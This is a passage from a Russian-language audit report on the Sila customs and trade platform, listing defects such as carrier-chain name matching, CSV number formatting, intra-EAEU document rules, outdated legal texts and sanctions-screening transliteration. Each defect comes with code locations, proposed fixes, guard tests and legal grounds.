- **Открывает снова:** L1-13 (исправлено `a16eca4f`, вернулось в `7b759c04`)
- **Где:** импортер, брокер, таможня → досье → Проверки → «Договоры составляют одну цепь перевозчиков» и «Компоненты ввозятся по решению о классификации»
- **Что не так:** `checkLaw("carriers")` и `checkLaw("parts")` возвращают `undefined` (`repro/RL/RL-04.test.ts`). В `CHECK` (`engine.ts:1814`) и `CHECK_LAW` (`check-law.ts:14`) этих ключей нет, а `checks.tsx:103` строку «Правило» без них не рисует.
- **Правило:** Страж `server/test/core-spec.test.ts:126` ищет ключи проверок только в тексте `engine.ts`, а `chainCheck` и `partsCheck` живут в `road.ts`. `Check.key` имеет тип `string` (`types.ts:774`), поэтому компилятор не требует ключ из `CHECK`. Любая проверка вне `engine.ts` выпадает.
- **Код (все места):** `web/src/lib/sila/road.ts:49`, `web/src/lib/sila/road.ts:85`, `web/src/lib/sila/engine.ts:1814`, `web/src/lib/sila/check-law.ts:14`, `web/src/lib/sila/check-law.ts:105`, `web/src/lib/sila/types.ts:774`, `server/test/core-spec.test.ts:126`, `web/src/components/sila/checks.tsx:103`
- **Функции:** CHECK, CHECK_LAW, checkLaw, Check
- **Те же файлы правят:** FD-01, RL-02, FD-02, PS-02, RL-03, FD-08
- **Исправление:** `web/src/lib/sila/engine.ts:1814 CHECK`: добавить `carriers: "carriers"`, `parts: "parts"`. `web/src/lib/sila/check-law.ts:14 CHECK_LAW`: две записи с правилом и ссылками на `cmr` (ст. 34, 35) и `eaeu-customs-code` (117), `ru-fz-289-2018` (16, 103). `web/src/lib/sila/types.ts:774`: `key: CheckKey`.
- **Страж:** `types.ts:774` `Check.key: CheckKey`: компилятор держит правило для всех производителей проверок в любом файле. Тест `core-spec.test.ts:126` можно оставить как есть.
- **Воспроизведение:** `repro/RL/RL-04.test.ts` (красный); проба `RL-01.probe` печатает `checkLaw(parts)` и `checkLaw(carriers)` как `undefined`; чтение `core-spec.test.ts:126–137`
- **Готово, когда:** `repro/RL/RL-04.test.ts` зелёный; `tsc` падает на `key: "что-то"` вне `CHECK`
- **Основание:** Решение по L1-13 (первый аудит, `a16eca4f`); КДПГ ст. 34–35 (копия библиотеки `cmr`); ТК ЕАЭС ст. 117 (docs.eaeunion.org, официально); 289-ФЗ ст. 16, 103 (официальная копия библиотеки, редакция 04.08.2026); прочитано 14.12.2026
- **Внесено:** `7b759c04`, 14.12.2026, «Road transit review (TR-01..TR-04)…». Исправленный ранее `a16eca4f`, 08.12.2026, «Audit L1-13, L1-08: CHECK_LAW typed by CheckKey…»; страж того исправления смотрит только `engine.ts`
- **Размер:** S; ждёт: вместе с RL-02 (та же проверка `partsCheck`)

### 12. FD-02 (средняя): Импортеру и брокеру при перецепке показывается «Договоры не складываются в одну цепочку», хотя договоры составляют цепочку

- **Где:** Импортер / брокер → досье (авто, перецепка) → проверки → «Цепочка перевозчиков»
- **Что не так:** Проба `repro/FD/road-chain-names.test.ts` (каждый случай — одна цепочка без разрыва): (1) «Общество с ограниченной ответственностью «ТрансВосток»» в одном договоре и «ООО «ТрансВосток»» в следующем — `fail`; (2) «ИП Петров П.П.» и «Индивидуальный предприниматель Петров Петр Петрович» — `fail`; (3) «ООО «ТрансВосток»» в российском договоре и «TransVostok LLC» в иностранном — `fail`; (4) экспедитор заключил отдельный договор на каждое плечо перецепки (ООО «Экспедитор» → Anadolu Lojistik A.S., ООО «Экспедитор» → ООО «ТрансВосток») — `fail`; (5) один и тот же договор загружен дважды (копия и оригинал) — `fail`. Текст на экране: «Договоры не складываются в одну цепочку… исправьте наименования так, как они указаны в договорах» — а наименования указаны верно. «A.Ş.» и «AŞ» проходят.
- **Правило:** `web/src/lib/sila/road.ts:18 partyKey` убирает из имени только сокращённые формы из `FORMS` (`road.ts:15`): полные «общество с ограниченной ответственностью», «индивидуальный предприниматель», «акционерное общество» остаются словами имени; инициалы «П.П.» против полного отчества не сводятся; кириллица и латиница не сравниваются. `road.ts:27 carrierChain` признаёт только линейную цепочку с одним началом: два договора с одним заказчиком (дерево) или два одинаковых договора дают «разрыв». В репозитории уже есть свод полных и сокращённых форм (`@core/legal-forms`: `FULL_FORMS`, `LEGAL_FORMS`, им пользуется проверка по санкционным перечням, `server/src/screening/match.ts:1`), но `road.ts` его не читает.
- **Код (все места):** `web/src/lib/sila/road.ts:18`, `web/src/lib/sila/road.ts:15`, `web/src/lib/sila/road.ts:27`, `web/src/lib/sila/road.ts:44`, `web/src/lib/sila/engine.ts:2406`, `web/src/lib/sila/msg-catalogue.ts:297`
- **Функции:** partyKey, FORMS, carrierChain, chainCheck
- **Те же файлы правят:** FD-01, RL-02, RL-04, PS-02, FD-03, FD-08
- **Исправление:** `road.ts partyKey`: убирать формы по `FULL_FORMS` и `LEGAL_FORMS` из `@core/legal-forms` (одна таблица форм на продукт), для ИП сводить имя к фамилии и инициалам, кириллицу переводить в латиницу по ГОСТ 7.79/ICAO 9303 до сравнения; `road.ts carrierChain`: удалять повторные звенья (одинаковые `orderedBy`+`carriedBy`), допускать несколько звеньев от одного заказчика (последовательные плечи одного экспедитора) и требовать только, чтобы каждый перевозчик, кроме последнего, был заказчиком следующего звена или стоял в том же звене-родителе.
- **Страж:** `server/test/road-carriage.test.ts`: для каждой формы из `FULL_FORMS`/`LEGAL_FORMS` полная и сокращённая запись одной организации дают один `partyKey`; для каждой пары «ИП Фамилия И.О.» / «Индивидуальный предприниматель Фамилия Имя Отчество» — один ключ.
- **Воспроизведение:** Ядро на `seed()`; `cd server && npx vitest run --dir ../docs/build/audit/2026-12-14/repro/FD road-chain-names`: 5 из 5 падают (`state: "fail"`). Тексты ответа: `repro/FD/probe-road.test.ts` (вывод в файл `FD_OUT`).
- **Готово, когда:** `repro/FD/road-chain-names.test.ts`: до исправления 5 из 5 падают, после 5 из 5 проходят; страж по всем формам проходит
- **Основание:** КДПГ (Женева, 19.05.1956), ст. 34 и 35 п. 1: «Если перевозка, условия которой определяются одним-единственным договором, выполняется последовательно несколькими дорожными транспортерами…»; https://unece.org/DAM/trans/conventn/cmr_r.pdf, прочитано 14.12.2026, официальный текст ООН. ГК РФ ст. 785, 801 — по цитате правил `catalog.ts`, у источника не проверялось мной.
- **Внесено:** `7b759c04` (14.12.2026, «Road transit review (TR-01..TR-04): carrier's documents, change of truck, goods in parts, summary specification»)
- **Размер:** S

## `web/src/lib/sila/summary-spec.ts` · `summarySpec`, `summarySpecCsv`

### 13. RL-05 (средняя): Брокер получает спецификацию без страны происхождения, веса нетто и номера товара ДТ, поэтому сверять её со строками ДТ приходится вручную

- **Открывает снова:** TR-04
- **Где:** брокер → досье с двумя и более инвойсами → Декларация → «Сводная спецификация» (таблица и CSV)
- **Что не так:** `SpecRow` (`summary-spec.ts:8`) и заголовок CSV (`summary-spec.ts:30`): «№; Инвойс; Дата; Наименование товара; Код ТН ВЭД ЕАЭС; Количество; Ед. изм.; Мест; Вес брутто, кг; Стоимость; Валюта». Нет страны происхождения (граф 16 и 34), веса нетто (граф 38) и номера товара ДТ (граф 32). Две строки с одним кодом и разным происхождением попадают в разные товары ДТ, но в спецификации неразличимы.
- **Правило:** `web/src/lib/sila/summary-spec.ts:15 summarySpec` и `:28 summarySpecCsv`: строка строится из строки инвойса без `origin`, `netKg` и номера позиции из `declItems`. Это касается каждого досье с несколькими инвойсами.
- **Код (все места):** `web/src/lib/sila/summary-spec.ts:15`, `web/src/lib/sila/summary-spec.ts:28`, `web/src/lib/sila/filing.ts:641`
- **Функции:** summarySpec, summarySpecCsv, declItems
- **Те же файлы правят:** RL-01, PS-01, RL-08
- **Исправление:** `summary-spec.ts:8 SpecRow`: добавить `origin`, `netKg`, `item`. `summarySpec`: номер товара брать из `declItems(st, s)` (`filing.ts:641`, поле `lines`), а не вычислять заново. `summarySpecCsv`: столбцы «Страна происхождения», «Вес нетто, кг», «№ товара в ДТ».
- **Страж:** Не нужен: тест `summarySpec` (`server/test/road-carriage.test.ts`, TR-04) проверяет новые столбцы и равенство итогов товару ДТ.
- **Воспроизведение:** `repro/RL/RL-05.test.ts` (красный); чтение `summary-spec.ts` и теста `road-carriage.test.ts` (TR-04)
- **Готово, когда:** `repro/RL/RL-05.test.ts` зелёный; тест TR-04 видит номер товара ДТ в каждой строке
- **Основание:** Порядок заполнения ДТ, Решение КТС № 257, Инструкция п. 6, графы 31, 32, 34, 38 (редакция 20.10.2026, sudact.ru, неофициально, прочитано 14.12.2026); ТК ЕАЭС ст. 325 (официальная копия библиотеки). Единой формы сводной спецификации право не устанавливает: это практика, отсюда уверенность «средняя».
- **Внесено:** `7b759c04`, 14.12.2026, «Road transit review (TR-01..TR-04)…»
- **Размер:** S

### 14. PS-01 (средняя): Брокер сохраняет сводную спецификацию, а Excel или Calc читают количество, вес и стоимость как текст и превращают код 0702000007 в число 702000007

- **Открывает снова:** TR-04 (новое в той же работе; состав столбцов — RL-05)
- **Где:** импортер или брокер → досье с двумя и более инвойсами → «Товары и пошлины» → «Сводная спецификация» → «Сохранить таблицу» (и таблица над кнопкой)
- **Что не так:** `summarySpecCsv` пишет числа через `String()` с десятичной точкой (`12.5;кг;3;1250.75;4500.5`). Русская локаль читает дробные числа с точкой как текст: их нельзя сложить. Код пишется голыми цифрами: 0702000007 становится числом 702000007, без ведущего нуля. Это все коды групп 01–09. Проверено LibreOffice с русской локалью (фильтр CSV 59,34,76, язык 1049). На экране та же таблица показывает вес и количество без русского формата: `{r.grossKg}` даёт «1250.75», `${r.qty}` даёт «12.5 кг». Код показан без группировки, а в других местах Sila пишет «6109 10 000 0».
- **Правило:** `web/src/lib/sila/summary-spec.ts:28 summarySpecCsv` (ячейка `cell`, строка 31) и `web/src/components/sila/goods.tsx:143 SummarySpec` (ячейки 165–172). Касается каждого досье с несколькими инвойсами.
- **Код (все места):** `web/src/lib/sila/summary-spec.ts:28`, `web/src/components/sila/goods.tsx:143`
- **Функции:** summarySpecCsv, SummarySpec
- **Те же файлы правят:** RL-05, RL-08
- **Исправление:** `summary-spec.ts:29`: в `cell` числа выводить через общий форматтер чисел с русской запятой, код (`r.hs`) — как текст для таблиц. `goods.tsx:165–172`: `fmtNum` (`web/src/lib/format.ts:118`) и `dotted(r.hs)` (`tariff.ts:340`).
- **Страж:** Не нужен отдельный: тест `summarySpecCsv` (TR-04) проверяет `1250,75` и сохранность кода с нулём.
- **Воспроизведение:** `repro/PS/PS-01.test.ts` (красный: `expected '12.5' to be '12,5'`); CSV открыт в LibreOffice с русской локалью, типы ячеек прочитаны (`shots/PS/PS-01-summary-spec-calc-ru.png`)
- **Готово, когда:** `repro/PS/PS-01.test.ts`: было 2 красных (точка в дробных, голый код `0702000007`), станет 2 зелёных
- **Основание:** Практика: русская локаль таблиц (десятичная запятая). Норма права формы CSV не задаёт. Правило проекта о русском формате чисел (CLAUDE.md, «the country's own language first»).
- **Внесено:** `7b759c04`, 14.12.2026, «Road transit review (TR-01..TR-04): carrier's documents, change of truck, goods in parts, summary specification»
- **Поправка проверяющего (обязательна):** Правило шире: Sila делает два CSV, и оба ломаются в русской таблице. journalCsv (finance.ts:139–147, ведомость для бухгалтерии) пишет суммы с точкой (текст, не число) и ИНН голыми цифрами: ИНН с ведущим нулём (регионы 01–09, например 0274…) теряет ноль. Исправление: одна функция записи CSV для обоих (разделитель «;», десятичная запятая, коды ТН ВЭД и ИНН как текст, защита от формул из SR-14); страж — тест этой функции и проверка, что ни один другой источник text/csv не строит ячейки сам.
- **Размер:** S

## `web/src/lib/sila/catalog.ts` · `ruleApplies`

### 15. PS-02 (средняя): Импортер везёт товар из Казахстана на условиях FCA и получает обязательную строку «Счет за фрахт», которую объясняют таможенной стоимостью, хотя ДТ нет

- **Где:** импортер → новое досье из Казахстана или Беларуси → «Документы»: строка «Счет за фрахт» (подсказка «?»), блок «Желательно добавить» → «Страховой сертификат или полис»
- **Что не так:** Правила `T-FREIGHT` и `T-INSBUYER` не исключают поставки внутри Союза (нет `union: false`, как у `B-MANDATE`). На SF-26-01002 (KZ, FCA Almaty) импортеру ставится обязательная строка «Счет за фрахт» с примечанием «Фрахт до места прибытия на таможенную территорию ЕАЭС, который включается в таможенную стоимость (ст. 40 ТК ЕАЭС)». На SF-26-01001 (KZ, CPT) в «Желательно добавить» написано «Если вы застраховали товары: таможня добавляет премию к стоимости». `rowDueWords` даёт «До декларирования» для `B-CONTRACT` и `T-FREIGHT`. На экране импортера это скрыто, но `link-words.ts:181` показывает это на ссылке стороны, если фрахт за экспедитором.
- **Правило:** `web/src/lib/sila/catalog.ts:938` (`T-FREIGHT`, примечание 940), `:951` (`T-INSBUYER`, `optional` 955); отбор правил `web/src/lib/sila/engine.ts:201 ruleApplies` (условие `when.union`, строка 203); `web/src/lib/sila/engine.ts:1116 rowDueWords`. Касается каждого досье из государства ЕАЭС на условиях, где фрахт или страхование за покупателем (EXW, FCA, FAS, FOB, CFR, CPT).
- **Код (все места):** `web/src/lib/sila/catalog.ts:938`, `web/src/lib/sila/catalog.ts:951`, `web/src/lib/sila/engine.ts:201`, `web/src/lib/sila/engine.ts:1116`
- **Функции:** ruleApplies, rowDueWords
- **Те же файлы правят:** FD-01, RL-02, RL-04, FD-02, FD-08
- **Исправление:** `catalog.ts:938` и `:951`: добавить `union: false` в `when` (как `B-MANDATE`, `catalog.ts:668`). `catalog.ts:665 B-CONTRACT`: срок для поставки внутри Союза — веха заявления о ввозе («После прибытия»). Вариант: `rowDueWords` берёт веху из одного факта «есть ли ДТ» (`withinUnion`), а не из правила.
- **Страж:** Тест правил на досье из KZ/BY по всем условиям поставки: ни одной строки с основанием ТК ЕАЭС ст. 38–40 и ни одной «До декларирования» (`repro/PS/PS-02.test.ts` как образец).
- **Воспроизведение:** `repro/PS/PS-02.test.ts` (красный: строка FREIGHT есть; в «Желательно добавить» «customs adds the premium»); на экране SF-26-01001 и SF-26-01002 в ru и en (`run/union.cjs`, `run/union-fca.cjs`)
- **Готово, когда:** `repro/PS/PS-02.test.ts`: было 2 красных (FREIGHT в списке; «таможня добавляет премию»), станет 2 зелёных
- **Основание:** Договор о ЕАЭС, прил. 18 (Протокол о косвенных налогах), п. 13, 14: база НДС — стоимость приобретённых товаров, то есть цена сделки, подлежащая уплате поставщику. Прочитано на consultant.ru и docs.cntd.ru (неофициально) и в PDF ЕЭК eec.eaeunion.org (официально), 14.12.2026. ТК ЕАЭС ст. 40 п. 1 пп. 6 говорит о таможенной стоимости ввозимых в Союз товаров (копия библиотеки).
- **Внесено:** Строки правил: `63f140df`, 18.11.2026, «Sila v2026.11.18 for the Russian adaptation». Поставка внутри Союза без ДТ: `57596993`, 06.12.2026, «QA CW-06 RC-05: goods of the Union ask no broker and no ДТ…» — исключила брокера и ДТ, но не эти строки.
- **Размер:** S

## `web/src/lib/sila/check-law.ts`

### 16. RL-03 (средняя): Ссылка на «Решение КТС № 257» открывает Порядок 2010 года (ТН ВЭД ТС, ТК ТС), а лист ДТ строится по действующему

- **Где:** любое досье → Проверки → «Сертификат на партию охватывает места…» → «Правило» → ссылка; библиотека права
- **Что не так:** `web/public/law/cu-257-2010.json` — первый текст: «ТН ВЭД ТС», «статьей 185 Кодекса» (ТК ТС), слова «компонент» в нём нет, нет `source.wording`. В `law-ru.ts:86` акт подан без отметки, что текст первоначальный. `check-law.ts:64` (`cover-weights`) ссылается на его п. A1-15. Из 269 файлов библиотеки у 189 нет даты редакции (`source.wording`), в том числе у всех актов cu- и eec-. Страж `law-corpus.test.ts:89` ловит ссылки на первоначальный текст, только если в библиотеке есть двойник `-current`; у 257 его нет, поэтому ссылка проходит.
- **Правило:** `server/test/law-corpus.test.ts:89` (страж L1-07): проверяет ссылки только на акты, у которых уже есть двойник `-current`. Ошибка не в одной ссылке: любой изменённый акт ЕЭК или КТС без двойника проходит.
- **Код (все места):** `web/src/lib/sila/check-law.ts:64`, `web/src/lib/sila/law-ru.ts:86`, `web/public/law/cu-257-2010.json`, `server/test/law-corpus.test.ts:89`
- **Те же файлы правят:** RL-04
- **Исправление:** `scripts/law/sources.json`: добавить `cu-257-2010-current` (действующая редакция с docs.eaeunion.org) и перевести ссылку `check-law.ts:64` на него. В `law-ru.ts` поле `amended: true` для актов, у которых портал показывает «имеются изменения и дополнения» (наблюдатель уже читает этот признак, L1-11).
- **Страж:** `server/test/law-corpus.test.ts`: для всех ссылок (`all`) на акт с `amended: true` библиотека держит двойник `-current` с `source.wording`; иначе тест падает.
- **Воспроизведение:** Разбор `cu-257-2010.json` (в тексте «ТН ВЭД ТС» есть, «ТН ВЭД ЕАЭС» и «компонент» нет); подсчёт `source.wording` по 269 файлам; чтение `law-corpus.test.ts:89–93`
- **Готово, когда:** Страж в `law-corpus.test.ts` проходит; `cu-257-2010-current.json` содержит разд. X.2 и «ТН ВЭД ЕАЭС»
- **Основание:** Решение КТС № 257, действующая редакция (sudact.ru, редакция 20.10.2026, неофициально, прочитано 14.12.2026); первоначальный текст: docs.eaeunion.org/documents/214/946/ (официально, копия в библиотеке прочитана 23.11.2026)
- **Внесено:** `b8b16ed8`, 22.11.2026, «Ingest the Russian and EAEU legal corpus, and give the platform Russian»; файл переснят в `a818e63c`, 23.11.2026, тоже первоначальный текст
- **Поправка проверяющего (обязательна):** Страж заменён. Предложенный страж держится на поле amended, которое ставят руками, и снова пропустит изменённый акт без отметки. Правило: каждый акт, на который ссылается продукт (CHECK_LAW, law-ru.ts, правила каталога), имеет source.wording (дату редакции) или явную отметку asAdopted; акт, у которого портал показывает «имеются изменения» (наблюдатель L1-11 это уже читает), без двойника -current валит тест. Сейчас таких без даты редакции 189 из 269.
- **Размер:** S

## `web/src/lib/sila/library.ts`

### 17. PS-07 (средняя): По-английски CMR «нужна, например через Пограничный», по-русски «например через МАПП Верхний Ларс»; накладная AWB «нужна при ввозе через Шереметьево»

- **Где:** подсказка «?» у названия документа в досье («Что такое…»), окно «Добавить документ», `/faq`
- **Что не так:** В `library.ts` (`here`) и `faq.ts`:
- **Правило:** `web/src/lib/sila/library.ts` (`E(…)`, строки 53, 59, 64, 69, 72, 80), выводит `web/src/lib/sila/terms.ts:75 docHelp`; `web/src/lib/faq.ts:30`. Касается каждого досье с этими документами.
- **Код (все места):** `web/src/lib/sila/library.ts:53`, `web/src/lib/faq.ts:30`
- **Те же файлы правят:** PS-06
- **Исправление:** `library.ts:53, 59, 64, 69, 72, 80` и `faq.ts:30`: выровнять английский и русский по общему правилу, Саудовскую Аравию убрать.
- **Страж:** Один страж на класс: `repro/PS/PS-07.test.ts`. Для каждого Bi библиотеки, FAQ (и, в стражах `scripts/check.sh`, каждого Bi ядра и каталога сообщений) множества названных постов и стран в en и ru совпадают. Сейчас он находит ровно 4 записи (FBL, AWB, CMR, CIM). Расхождение видов транспорта (FAQ) вписано руками: проверка по основам слов для них слишком шумная.
- **Воспроизведение:** `repro/PS/PS-07.test.ts` (красный: 4 записи); подсказка CMR на экране SF-26-0389 в ru и en (`run/cmrshot.cjs`)
- **Готово, когда:** `repro/PS/PS-07.test.ts`: было 4 записи, станет 0; FAQ en называет железную дорогу
- **Основание:** ТК ЕАЭС ст. 89 п. 1 (транспортные документы — для всех видов транспорта, без поста), копия библиотеки; правило «One sentence per meaning … in every language» (CLAUDE.md); `scripts/check.sh` (`check-home.mjs`) должен ловить места других рынков, но страну как место происхождения не ловит.
- **Внесено:** AWB, CMR, CIM: `3cb837b0`, 23.11.2026, «Russia: … out of the rules, the data, the tests and the tools» (заголовок сокращён: он называет прежний рынок) (до него текст называл аэропорт прежнего рынка). FBL: `63f140df`, 18.11.2026. FAQ: `0387aac5`, 23.11.2026, «Russia: Russian banks, … FAQ»
- **Размер:** S

## `server/src/screening/match.ts` · `howSame`

### 18. FD-06 (средняя): «Boris Kotov» (как фамилию пишут иностранные документы) даёт совпадение с записью «КИТОВ БОРИС ПЕТРОВИЧ» перечня Росфинмониторинга

- **Открывает снова:** A7-01 (исправлено `56514ded`, 08.12.2026; исправлено на примере кириллицы, а не в правиле)
- **Где:** Администратор Sila → «Проверка компаний» → карточка компании или лица → строка «Санкционные списки»; ежедневная повторная проверка (сервер)
- **Что не так:** `repro/FD/A7-01-latin.test.ts`: `nameMatch("person", words("Boris Kotov"), words("КИТОВ БОРИС ПЕТРОВИЧ"))` — совпадение, обе фамилии с оценкой `"spelling"`; `Index.screen` даёт 1 попадание. Для «Котов» кириллицей против «КИТОВ» совпадения нет.
- **Правило:** `server/src/screening/match.ts:67 howSame`: два кириллических слова совпадают только при равенстве (`match.ts:68`), но кириллица против латиницы сравнивается по `skeleton` (`match.ts:53`), который выбрасывает гласные: Kotov → `ktv`, КИТОВ → `ktv`. Исправление A7-01 закрыло пример (обе стороны кириллицей), а не правило (русская фамилия в любом алфавите). Так для всех пар, где у стороны досье имя латиницей (поставщик, перевозчик, банк продавца, директор иностранной компании), а запись перечня кириллицей.
- **Код (все места):** `server/src/screening/match.ts:67`, `server/src/screening/match.ts:53`, `server/src/screening/match.ts:83`, `server/src/screening/match.ts:174`
- **Функции:** howSame, skeleton, nameMatch
- **Исправление:** `match.ts howSame`: если ровно одно слово кириллическое — переводить его в латиницу (паспортная таблица, уже частично есть в `skeleton`, `match.ts:56–58`) и сравнивать с латинским словом как `"same"`/`"spelling"` только при равенстве транслитераций (с допусками ICAO: kh/h, iy/y), без выбрасывания гласных.
- **Страж:** `server/test/screening*.test.ts`: для каждой пары из таблицы первого аудита (Котов/Хотов, Жуков/Зуков, Шаров/Саров, Котов/Китов) совпадения нет и когда одна сторона записана латиницей по ICAO 9303.
- **Воспроизведение:** `cd server && npx vitest run --dir ../docs/build/audit/2026-12-14/repro/FD A7-01-latin` (падает: `{ match: true, hits: 1, how: ["spelling","spelling"] }`); доказательство первого аудита `server/test/zz-audit/A7-01.test.ts` проходит (кириллица против кириллицы).
- **Готово, когда:** `repro/FD/A7-01-latin.test.ts`: до исправления падает, после проходит; `zz-audit/A7-01.test.ts` продолжает проходить
- **Основание:** Карточка первого аудита A7-01 (средняя); решение В-06 (совпадение — флаг). Правило транслитерации: Приказ МИД России № 4271 (ICAO 9303) — у источника мной не проверялся, приведён как ориентир исправления, не как основание дефекта.
- **Внесено:** сравнение по скелету через алфавиты: с начала истории клона (`63f140df`); исправление A7-01 только для кириллицы: `56514ded` (08.12.2026, «Audit A7-01 L3-01 L3-04 В-09: screening keeps Russian letters apart…»)
- **Размер:** M

## `web/src/lib/sila/actions.ts` · `bankAct`, `requestInvoice`, `createShipment`

### 19. FD-05 (средняя): Банк может записать «документы соответствуют», «расхождения», «выданы», «оплачено», получение оригиналов без своего номера: поле подписано «Ваш номер (необязательно)»

- **Где:** Банк → досье → комплект документов → действие с комплектом (форма с полем номера)
- **Что не так:** `repro/FD/bank-ref.test.ts`: на SF-26-0415 банк `severny` отмечает получение оригиналов с номером `""` и записывает `recordBankAct(..., "complying", "")` — оба приняты, в акте `ref: ""`. На экране поле номера во всех формах банка подписано «Ваш номер (необязательно)».
- **Правило:** `web/src/lib/sila/actions.ts:4767 bankAct`: номер не проверяется (`ref: ref.trim()` пишется как есть); схема `server/src/core/registry.ts:277 recordBankAct` — `text(80)` без минимальной длины (`registry.ts:19`). Так для всех видов акта (`complying`, `discrepant`, `returned`, `presented`, `released`, `accepted`, `unpaid`, `dishonoured`, `paid`, `remitted`) и для `receiveOriginals`.
- **Код (все места):** `web/src/lib/sila/actions.ts:4767`, `web/src/lib/sila/actions.ts:4748`, `server/src/core/registry.ts:277`, `web/src/components/sila/bank-acts.tsx:157`, `web/src/components/sila/bank-acts.tsx:569`, `web/src/components/sila/bank-acts.tsx:693`, `web/src/components/sila/bank-acts.tsx:767`, `web/src/components/sila/bank-acts.tsx:800`, `web/src/components/sila/credit-cancel.tsx:37`
- **Функции:** bankAct, recordBankAct
- **Те же файлы правят:** FD-01, SR-05, FD-11, SR-19, FD-14
- **Исправление:** `actions.ts bankAct`: `need(ref.trim(), "no_ref", "Give your reference", "Укажите ваш номер")`; то же в `receiveOriginals` (`actions.ts:4996`, схема `registry.ts:312` `text(80).optional()`); в `bank-acts.tsx` подпись `BANK_ACTS_UI.yourReference` вместо `yourReferenceOptional` и кнопка неактивна без номера.
- **Страж:** Не нужен: после исправления правило одно (`bankAct`), его проверяет любой тест банка с пустым номером.
- **Воспроизведение:** Ядро на `seed()`: `cd server && npx vitest run --dir ../docs/build/audit/2026-12-14/repro/FD bank-ref` (падает: акт записан без номера).
- **Готово, когда:** `repro/FD/bank-ref.test.ts`: до исправления падает (акт принят), после проходит (отказ `no_ref`)
- **Основание:** Принцип CLAUDE.md «decisions stay with whoever owns them… records the decision with that body's reference»; пункт 6 задания FD «the bank's reference on every bank act».
- **Внесено:** с начала истории клона (`63f140df`, 18.11.2026)
- **Размер:** S

### 20. FD-11 (низкая): Администратор импортера может запросить счёт на 1 ₽ или 999 ₽

- **Открывает снова:** В-41 (принято в фазе D по `SCREENS.html`, решение 4)
- **Где:** Импортер (администратор) → «Баланс и счета» → «Пополнить по счёту»
- **Что не так:** `repro/FD/topup-minimum.test.ts`: `requestInvoice(st, imp, 1)` и `requestInvoice(st, imp, 999)` выставляют счёт; текст отказа говорит «от 1 до 10 000 000».
- **Правило:** `web/src/lib/sila/actions.ts:6473 requestInvoice`: `rub >= 1`.
- **Код (все места):** `web/src/lib/sila/actions.ts:6473`, `web/src/lib/sila/payments.ts:116`, `web/src/app/trade/balance/page.tsx`
- **Функции:** requestInvoice, SETUP_FEE
- **Те же файлы правят:** FD-01, FD-05, SR-05, PS-09, FD-14
- **Исправление:** `actions.ts requestInvoice`: нижняя граница — наименьшая ступень платы из `payments.ts:116 SETUP_FEE` (экспортировать её или читать `setupFee(0)`), а не число; текст отказа из каталога с этой величиной.
- **Страж:** Не нужен: граница читается из таблицы ступеней (одна функция на факт).
- **Воспроизведение:** `cd server && npx vitest run --dir ../docs/build/audit/2026-12-14/repro/FD topup-minimum` (2 из 3 падают: 1 ₽ и 999 ₽ приняты; 1 000 ₽ проходит).
- **Готово, когда:** `repro/FD/topup-minimum.test.ts`: до исправления 2 падают, после 3 проходят
- **Основание:** Решение владельца В-41 и принятые экраны фазы D (`SCREENS.html`, 08.12.2026, окно 2.2, решение 4).
- **Внесено:** `586d63bd` (08.12.2026, «Audit В-41: the billing switch, the importer's journal, the fee charged once at opening, top-up invoice and its recording»); не исправлено в `c49032ca` после приёма экранов фазы D
- **Размер:** S

### 21. FD-14 (низкая): `22_FUNCTIONAL_SPEC.md` §4: «Open a file — Importer; or a broker for a client», «Correct details, cancel — Importer, or the broker who opened it», хотя брокер досье не открывает

- **Где:** `research/22_FUNCTIONAL_SPEC.md:92`, `:104`
- **Что не так:** `createShipment` отказывает брокеру (`client_opens`, `web/src/lib/sila/actions.ts:1083`), а спецификация называет его открывающим и исправляющим «открытое им».
- **Правило:** `research/22_FUNCTIONAL_SPEC.md:92`, `:104` (не обновлены после решения владельца).
- **Код (все места):** `web/src/lib/sila/actions.ts:1083`
- **Функции:** createShipment
- **Те же файлы правят:** FD-01, FD-05, SR-05, FD-11
- **Исправление:** Исправить две строки §4 спецификации.
- **Страж:** Не нужен.
- **Воспроизведение:** Чтение спецификации и `actions.ts` (`createShipment`, отказ `client_opens`).
- **Готово, когда:** Строки §4 совпадают с `policy.ts` для открытия, исправления и отмены досье
- **Основание:** Решение владельца 03.11.2026 (брокер досье не открывает; приложение A задания).
- **Внесено:** с начала истории клона (`63f140df`)
- **Размер:** S

## `web/src/lib/sila/workflow/acts.ts` · `leadAct`

### 22. FD-03 (средняя): Банк, через который продавец представляет документы, видит на столе и в досье «Ваша работа по этому досье завершена», хотя документы ему ещё не представлены

- **Где:** Банк продавца → стол → досье SF-26-0415 (аккредитив) и SF-26-0405 (инкассо) → строка «где стоим»
- **Что не так:** Обход S-14 (`lc@cpexportbank.example`, SF-26-0415) и S-15 (`collections@aegeantrade.example`, SF-26-0405): первая строка досье «Доступ предоставлен компанией … Ваша работа по этому досье завершена» сразу после того, как продавец назвал банк. Ядро: `leadAct(st, SF-26-0415, now, <банк продавца>)` = `{ tone: "done", finished: true }` (`repro/FD/bank-seats.test.ts`, первый тест).
- **Правило:** `web/src/lib/sila/workflow/acts.ts:773 leadAct`: когда у организации нет ни открытого, ни ожидающего акта, возвращается `finished: !acts.some(... a.org === org ...)`, то есть «завершено» и для того, чья работа ещё не начиналась. У банка продавца в таблице актов есть только акт при электронном коносаменте (`workflow/acts.ts:390`, `if: eblOnFile || eblInSila`), без него — ни одного. `act-words.ts:994` выводит «lead.planOf.451». `plan.ts:424` исключает банк продавца из `away`, поэтому смягчённая формулировка «Сейчас от вас ничего не требуется» для него не срабатывает. Так для любого участника, у которого все акты впереди и не открыты.
- **Код (все места):** `web/src/lib/sila/workflow/acts.ts:773`, `web/src/lib/sila/workflow/acts.ts:390`, `web/src/lib/sila/workflow/act-words.ts:994`, `web/src/lib/sila/plan.ts:424`, `web/src/lib/sila/msg-catalogue.ts:1049`
- **Функции:** leadAct, lead.planOf.451
- **Те же файлы правят:** FD-01, FD-02, FD-08
- **Исправление:** `workflow/acts.ts leadAct`: `finished` только если у `org` есть хотя бы один акт в состоянии `done`; иначе `{ tone: "wait", on: <акт продавца «set.present»> }` для банка продавца. Либо в таблицу актов добавить акт банка продавца «передать документы банку-эмитенту / инкассирующему банку» (UCP 600 ст. 7 c; URC 522 ст. 4), открытый после представления продавцом.
- **Страж:** `server/test/steps-order.test.ts` (или тест таблицы актов): для каждой роли таблицы и каждого досье демо-данных `leadAct` даёт `finished: true` только при хотя бы одном сделанном акте этой организации.
- **Воспроизведение:** Стенд 8106, `repro/FD/stand-seats.mts --load`, `repro/FD/seats-walk.cjs` (места S-14, S-15); ядро `repro/FD/bank-seats.test.ts` (тест 1 падает: получено `{ tone: "done", finished: true }`).
